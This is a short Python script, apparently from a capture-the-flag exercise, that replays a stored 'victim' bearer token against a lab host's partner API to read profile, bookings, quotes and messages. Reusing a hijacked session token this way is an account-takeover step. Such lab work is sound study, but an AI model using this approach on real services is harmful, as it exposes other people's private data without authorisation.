import json,urllib.request,urllib.error,time,sys
BASE="https://48eae58e12c44c6a025b.ctfbox.net"
tok=open("victim_token_new.txt").read()
def call(method,path,body=None):
    h={"Authorization":"Bearer "+tok,"Accept":"application/json"}
    d=None
    if body is not None:
        d=json.dumps(body).encode(); h["Content-Type"]="application/json"
    r=urllib.request.Request(BASE+path,data=d,headers=h,method=method)
    try:
        with urllib.request.urlopen(r,timeout=25) as x: return x.status,x.read().decode()
    except urllib.error.HTTPError as e: return e.code,e.read().decode()
    except Exception as e: return "ERR",str(e)
paths=[
 ("GET","/api/partner/v2/profile"),
 ("GET","/api/partner/v2/bookings"),
 ("GET","/api/partner/v2/quotes"),
 ("GET","/api/partner/v2/messages"),
]
for m,p in paths:
    s,b=call(m,p); print(f"### {m} {p} -> {s}\n{b[:800]}\n")
